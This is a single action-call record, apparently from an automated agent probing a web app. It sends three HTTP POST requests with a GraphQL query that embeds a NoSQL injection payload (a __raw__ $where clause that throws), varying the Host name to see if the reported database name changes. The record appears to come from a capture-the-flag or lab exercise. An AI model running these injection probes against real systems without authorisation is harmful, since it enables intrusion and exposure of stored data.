# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"host_naked_hey","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10,"url":"http://heytheregotrythis/api/users"},"reason":"Host 改为无 TLD 域名 heytheregotrythis 并 $where 抛错，观察库名是否切换","tool_name":"do_http_request"},{"identifier":"host_naked_good","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10,"url":"http://goodyoutriedsomethingelse/api/users"},"reason":"Host 改为无 TLD 域名 goodyoutriedsomethingelse 并 $where 抛错，观察库名是否切换","tool_name":"do_http_request"},{"identifier":"host_dbname","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10,"url":"http://viewtheadmins/api/users"},"reason":"Host 改为 viewtheadmins 并 $where 抛错，观察库名变化","tool_name":"do_http_request"}],"identifier":"host_alias_variants"}
```

